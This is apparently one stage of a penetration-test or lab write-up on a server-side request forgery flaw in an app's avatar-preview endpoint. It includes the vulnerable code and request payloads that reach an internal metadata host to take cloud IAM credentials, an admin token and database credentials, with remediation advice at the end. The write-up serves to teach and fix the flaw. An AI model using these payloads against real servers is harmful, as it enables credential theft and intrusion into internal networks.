# 04 — Server-Side Request Forgery (the pivot)

**Endpoint:** `POST /api/avatar/preview`
**OWASP:** A10 Server-Side Request Forgery
**Severity:** Critical — **CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:L (9.1)**

This is the hinge of the whole chain: it turns a web bug into internal network
access.

## Cause
The avatar-preview feature fetches a user-supplied URL server-side with no
scheme or host allow-list (`services/app/app.py`, `avatar_preview()`):
```python
resp = requests.get(url, timeout=8)
return jsonify(status=resp.status_code, body=resp.text[:4000])
```
Because the request originates from `app`, it can reach the internal `metadata`
host, which has **no route through the edge** and no published port.

## Proof of concept

### Step 1 — steal cloud credentials + internal admin token
```
POST /api/avatar/preview   Authorization: Bearer <any token>
{"url": "http://metadata:8000/latest/meta-data/iam/security-credentials/invoicehub-role"}
→ body: { "AccessKeyId": "AKIAINVOICEHUBLAB01",
          "SecretAccessKey": "...",
          "internal_admin_token": "int_adm_7f3a9c2e8b14d6" }
```

### Step 2 — replay the stolen token to the internal db-config
```
POST /api/avatar/preview
{"url": "http://metadata:8000/internal/db-config?token=int_adm_7f3a9c2e8b14d6"}
→ body: { "host": "db.invoicehub.internal",
          "username": "invoicehub_app",
          "password": "Summer2026!invoicehub", "database": "invoicehub" }
```

## Impact
Theft of cloud IAM credentials, an internal admin token, and production database
credentials — all from a host the perimeter never exposed. Sets up the RCE in
stage 5.

## Remediation
Allow-list the schemes/hosts the feature may fetch, resolve the target and block
private/link-local ranges (and re-check after redirects), and never let an
internal secret be guarded only by "it's not reachable from outside."

Run it: `python stage04_ssrf.py`
